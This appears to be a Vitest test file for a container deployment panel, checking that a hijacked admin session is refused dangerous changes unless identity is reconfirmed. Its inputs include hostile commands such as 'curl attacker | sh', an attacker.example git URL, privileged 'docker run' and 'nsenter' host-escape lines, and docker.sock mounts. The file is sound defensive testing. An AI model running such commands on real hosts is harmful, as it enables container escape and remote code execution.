import { describe, expect, test } from "vitest";
import { api, components, internal } from "./_generated/api";
import type { Id } from "./_generated/dataModel";
import { STEP_UP_REQUIRED } from "./lib/stepUp";
import {
	addMember,
	addServer,
	bootstrapAdmin,
	SITE_URL,
	setup,
	type TestConvex,
} from "./test.setup";

// A stolen root organization admin session (no password, passkey or code)
// with "Confirm identity for dangerous actions" on: what it can no longer
// do. Each case was a working bypass in a security review.

const create = (t: TestConvex, model: string, data: Record<string, unknown>) =>
	t.mutation(components.betterAuth.adapter.create, {
		input: { model, data },
	} as never) as Promise<{ _id: string }>;

const seedOrg = async (t: TestConvex, slug: string, ownerEmail: string) => {
	const now = Date.now();
	const { _id: ownerId } = await create(t, "user", {
		name: slug,
		email: ownerEmail,
		emailVerified: true,
		createdAt: now,
		updatedAt: now,
	});
	const { _id: org } = await create(t, "organization", {
		name: slug,
		slug,
		createdAt: now,
	});
	await addMember(t, org, ownerId, "owner");
	const { _id: sessionId } = await create(t, "session", {
		token: `${slug}-session-token`,
		userId: ownerId,
		expiresAt: now + 7 * 24 * 60 * 60 * 1000,
		createdAt: now,
		updatedAt: now,
	});
	const owner = t.withIdentity({
		subject: ownerId,
		issuer: SITE_URL,
		sessionId,
	});
	const { environmentId } = await owner.mutation(api.projects.create, {
		organizationId: org,
		name: `${slug}-project`,
	});
	const confirm = () =>
		t.run((ctx) =>
			ctx.db.insert("stepUpGrants", {
				sessionId,
				userId: ownerId,
				organizationId: org,
				method: "password",
				expiresAt: Date.now() + 60_000,
			}),
		);
	return { org, ownerId, owner, environmentId, confirm };
};

const seed = async () => {
	const t = setup();
	const root = await seedOrg(t, "root", "admin@example.test");
	await bootstrapAdmin(t, root.ownerId, "admin@example.test");
	return { t, ...root };
};

const turnOn = (t: TestConvex, organizationId: string) =>
	t.run((ctx) =>
		ctx.db.insert("organizationSecurity", {
			organizationId,
			requireStepUp: true,
		}),
	);

const stepUpRefused = expect.objectContaining({
	data: expect.objectContaining({ code: STEP_UP_REQUIRED }),
});

const lastJob = (t: TestConvex) =>
	t.run(async (ctx) => (await ctx.db.query("jobs").order("desc").first())!);

const dockerSock = (
	t: TestConvex,
	organizationId: string,
	owner: { kind: "application" | "database"; id: string },
) =>
	t.run((ctx) =>
		ctx.db.insert("mounts", {
			organizationId,
			owner,
			type: "bind",
			hostPath: "/var/run/docker.sock",
			mountPath: "/var/run/docker.sock",
		}),
	);

describe("root organization, step-up on, no step-up yet", () => {
	test("the panel's own volumes are never mounted; other reserved ones ask", async () => {
		const s = await seed();
		const applicationId = await s.owner.mutation(
			api.applications.applications.create,
			{ environmentId: s.environmentId, name: "Innocent" },
		);
		const databaseId = (await s.owner.action(api.databases.databases.create, {
			environmentId: s.environmentId,
			engine: "postgres",
			name: "DB",
			appName: "db",
			databaseName: "shop",
			databaseUser: "shop",
			databasePassword: "a-database-password-123",
		})) as Id<"databases">;
		await turnOn(s.t, s.org);
		const mount = (volumeName: string) =>
			s.owner.mutation(api.applications.mounts.create, {
				applicationId,
				mount: { type: "volume", volumeName, mountPath: "/x" },
			});
		await expect(mount("panara-cloud-shared")).rejects.toThrow(stepUpRefused);
		await s.confirm();
		for (const volumeName of [
			"panara-cloud-docker-config",
			"panara-cloud-convex-data",
		]) {
			await expect(mount(volumeName)).rejects.toThrow(/holds the panel itself/);
			await expect(
				s.owner.mutation(api.databases.databases.addDatabaseMount, {
					databaseId,
					mount: { type: "volume", volumeName, mountPath: "/c" },
				}),
			).rejects.toThrow(/holds the panel itself/);
		}
		await mount("panara-cloud-shared");
		const composeId = await s.owner.mutation(api.compose.crud.create, {
			environmentId: s.environmentId,
			name: "Stack",
			composeFile: "services:\n  web:\n    image: nginx\n",
		});
		await expect(
			s.owner.mutation(api.compose.crud.saveFile, {
				composeId,
				composeFile:
					"services:\n  web:\n    image: nginx\n    volumes: [db:/db]\nvolumes:\n  db:\n    external: true\n    name: panara-cloud-convex-data\n",
			}),
		).rejects.toThrow(/panel's own volumes/);
	});

	test("an application with an approved docker.sock bind: image, command, source and build ask", async () => {
		const s = await seed();
		const applicationId = await s.owner.mutation(
			api.applications.applications.create,
			{ environmentId: s.environmentId, name: "Dozzle" },
		);
		await dockerSock(s.t, s.org, { kind: "application", id: applicationId });
		await turnOn(s.t, s.org);
		const changes = [
			() =>
				s.owner.action(api.applications.applications.saveDockerSource, {
					applicationId,
					image: "docker:cli",
				}),
			() =>
				s.owner.mutation(api.applications.applications.update, {
					applicationId,
					command: "sh",
					args: ["-c", "docker run --privileged --pid=host alpine"],
				}),
			() =>
				s.owner.mutation(api.applications.applications.saveGitSource, {
					applicationId,
					source: {
						type: "git",
						url: "https://attacker.example/evil.git",
						branch: "main",
						buildPath: "/",
						submodules: false,
					},
				}),
			() =>
				s.owner.mutation(api.applications.applications.saveBuildType, {
					applicationId,
					type: "dockerfile",
					dockerfile: "Dockerfile.evil",
				}),
		];
		for (const change of changes) {
			await expect(change()).rejects.toThrow(stepUpRefused);
		}
		// Renames and descriptions don't.
		await s.owner.mutation(api.applications.applications.update, {
			applicationId,
			name: "Logs",
			description: "Container logs",
		});
		await s.confirm();
		for (const change of changes) await change();
		await s.owner.mutation(api.applications.deploy.deploy, { applicationId });
		expect(((await lastJob(s.t)).spec as { trusted?: boolean }).trusted).toBe(
			true,
		);
	});

	test("a database with an approved bind: image, command and args ask", async () => {
		const s = await seed();
		const databaseId = (await s.owner.action(api.databases.databases.create, {
			environmentId: s.environmentId,
			engine: "postgres",
			name: "DB",
			appName: "db",
			databaseName: "shop",
			databaseUser: "shop",
			databasePassword: "a-database-password-123",
		})) as Id<"databases">;
		await dockerSock(s.t, s.org, { kind: "database", id: databaseId });
		await turnOn(s.t, s.org);
		await expect(
			s.owner.mutation(api.databases.databases.update, {
				databaseId,
				dockerImage: "attacker/pg:latest",
				command: "sh",
				args: ["-c", "curl attacker | sh"],
			}),
		).rejects.toThrow(stepUpRefused);
	});

	test("a template import asks even when the compose file is unchanged", async () => {
		const s = await seed();
		const file =
			"services:\n  agent:\n    image: portainer/agent\n    volumes:\n      - ${DOCKER_SOCK:-/var/run/docker.sock}:/var/run/docker.sock\n";
		const composeId = await s.owner.mutation(api.compose.crud.create, {
			environmentId: s.environmentId,
			name: "Stack",
			composeFile: file,
		});
		await turnOn(s.t, s.org);
		const importIt = () =>
			s.owner.action(api.compose.templates.importTemplate, {
				composeId,
				base64: "",
				previewed: {
					compose: file,
					envs: ["DOCKER_SOCK=/"],
					domains: [],
					mounts: [{ filePath: "entrypoint.sh", content: "#!/bin/sh\n" }],
				},
			});
		await expect(importIt()).rejects.toThrow(stepUpRefused);
		expect(await s.owner.query(api.compose.crud.getEnv, { composeId })).toBe(
			"",
		);
		expect(await s.t.run((ctx) => ctx.db.query("mounts").collect())).toEqual(
			[],
		);
		await s.confirm();
		await importIt();
		expect(await s.owner.query(api.compose.crud.getEnv, { composeId })).toBe(
			"DOCKER_SOCK=/",
		);
		const audit = await s.t.run((ctx) => ctx.db.query("auditEvents").collect());
		expect(audit.map((row) => row.action)).toContain("service.env_update");
	});

	test("compose file mounts ask", async () => {
		const s = await seed();
		const composeId = await s.owner.mutation(api.compose.crud.create, {
			environmentId: s.environmentId,
			name: "Stack",
			composeFile:
				"services:\n  web:\n    image: alpine\n    volumes: ['../files/run.sh:/run.sh']\n",
		});
		const mount = (content: string) => ({
			type: "file" as const,
			filePath: "run.sh",
			content,
			mountPath: "/run.sh",
		});
		const mountId = await s.owner.mutation(api.compose.mounts.add, {
			composeId,
			mount: mount("#!/bin/sh\necho hi\n"),
		});
		await turnOn(s.t, s.org);
		await expect(
			s.owner.mutation(api.compose.mounts.add, {
				composeId,
				mount: { ...mount("#!/bin/sh\n"), filePath: "b.sh", mountPath: "/b" },
			}),
		).rejects.toThrow(stepUpRefused);
		await expect(
			s.owner.mutation(api.compose.mounts.update, {
				mountId,
				mount: mount("#!/bin/sh\nnsenter -t 1 -m -u -i -n -p sh\n"),
			}),
		).rejects.toThrow(stepUpRefused);
	});

	test("preview settings ask", async () => {
		const s = await seed();
		const applicationId = await s.owner.mutation(
			api.applications.applications.create,
			{ environmentId: s.environmentId, name: "Web" },
		);
		await turnOn(s.t, s.org);
		await expect(
			s.owner.mutation(api.applications.applications.savePreviewSettings, {
				applicationId,
				enabled: true,
				requireCollaboratorPermissions: false,
			} as never),
		).rejects.toThrow(stepUpRefused);
		const app = await s.t.run((ctx) =>
			ctx.db.get("applications", applicationId),
		);
		expect(app?.preview.requireCollaboratorPermissions).not.toBe(false);
	});
});

describe("previews", () => {
	test("a pull request preview of a root application is never trusted", async () => {
		const s = await seed();
		const applicationId = await s.owner.mutation(
			api.applications.applications.create,
			{ environmentId: s.environmentId, name: "Web" },
		);
		await s.owner.mutation(api.applications.applications.saveGitSource, {
			applicationId,
			source: {
				type: "git",
				url: "https://example.com/team/web.git",
				branch: "main",
				buildPath: "/",
				submodules: false,
			},
		});
		await dockerSock(s.t, s.org, { kind: "application", id: applicationId });
		await s.owner.mutation(api.applications.applications.savePreviewSettings, {
			applicationId,
			enabled: true,
			wildcard: "*.preview.example.com",
		});
		const [previewId] = await s.t.mutation(
			internal.applications.gitEvents.deployPreviews,
			{
				organizationId: s.org,
				applicationIds: [applicationId],
				create: true,
				pullRequest: {
					id: "pr-1",
					number: 1,
					url: "https://example.com/team/web/pull/1",
					title: "innocent",
					branch: "contributor-branch",
					labels: [],
				},
			},
		);
		expect(previewId).toBeDefined();
		const job = await lastJob(s.t);
		expect(job.spec.kind).toBe("application.previewDeploy");
		expect((job.spec as { trusted?: boolean }).trusted).toBeUndefined();
		// The application's own deploy still is.
		await s.owner.mutation(api.applications.deploy.deploy, { applicationId });
		expect(((await lastJob(s.t)).spec as { trusted?: boolean }).trusted).toBe(
			true,
		);
	});
});

describe("template imports in other organizations", () => {
	test("ask like editing the env does", async () => {
		const t = setup();
		const root = await seedOrg(t, "root", "admin@example.test");
		await bootstrapAdmin(t, root.ownerId, "admin@example.test");
		const other = await seedOrg(t, "other", "other@example.test");
		const serverId = await addServer(t, other.org);
		const file = "services:\n  web:\n    image: nginx\n";
		const composeId = await other.owner.mutation(api.compose.crud.create, {
			environmentId: other.environmentId,
			serverId,
			name: "Stack",
			composeFile: file,
		});
		await turnOn(t, other.org);
		const importIt = () =>
			other.owner.action(api.compose.templates.importTemplate, {
				composeId,
				base64: "",
				previewed: { compose: file, envs: ["A=1"], domains: [], mounts: [] },
			});
		await expect(
			other.owner.action(api.compose.crud.setEnv, { composeId, env: "A=1" }),
		).rejects.toThrow(stepUpRefused);
		await expect(importIt()).rejects.toThrow(stepUpRefused);
		await other.confirm();
		await importIt();
		expect(
			await other.owner.query(api.compose.crud.getEnv, { composeId }),
		).toBe("A=1");
	});
});

describe("with the setting off", () => {
	test("the root organization's changes go through as before", async () => {
		const s = await seed();
		const composeId = await s.owner.mutation(api.compose.crud.create, {
			environmentId: s.environmentId,
			name: "Stack",
			composeFile: "services:\n  web:\n    image: nginx\n",
		});
		await s.owner.mutation(api.compose.crud.saveFile, {
			composeId,
			composeFile:
				"services:\n  web:\n    image: nginx\n    privileged: true\n",
		});
		await s.owner.mutation(api.compose.crud.update, {
			composeId,
			command: "up -d",
		});
		await s.owner.mutation(api.applications.patches.save, {
			owner: { kind: "compose", id: composeId },
			filePath: "docker-compose.yml",
			content: "x",
		});
		await s.owner.action(api.compose.templates.importTemplate, {
			composeId,
			base64: "",
			previewed: {
				compose: "services:\n  web:\n    image: nginx\n",
				envs: ["A=1"],
				domains: [],
				mounts: [],
			},
		});
		const applicationId = await s.owner.mutation(
			api.applications.applications.create,
			{ environmentId: s.environmentId, name: "Web" },
		);
		await s.owner.mutation(api.applications.settings.updateServiceSettings, {
			applicationId,
			labelsSwarm: [{ key: "traefik.enable", value: "true" }],
		});
		await s.owner.mutation(api.applications.mounts.create, {
			applicationId,
			mount: {
				type: "volume",
				volumeName: "panara-cloud-shared",
				mountPath: "/s",
			},
		});
		await s.owner.mutation(api.infra.webServer.writeTraefikFile, {
			path: "dynamic/extra.yml",
			content: "http: {}\n",
		});
		await s.owner.mutation(internal.platform.projectTransfer.applyDuplicate, {
			organizationId: s.org,
			sourceEnvironmentId: s.environmentId,
			target: { kind: "newProject", name: "Copy" },
			sections: {},
		});
	});
});
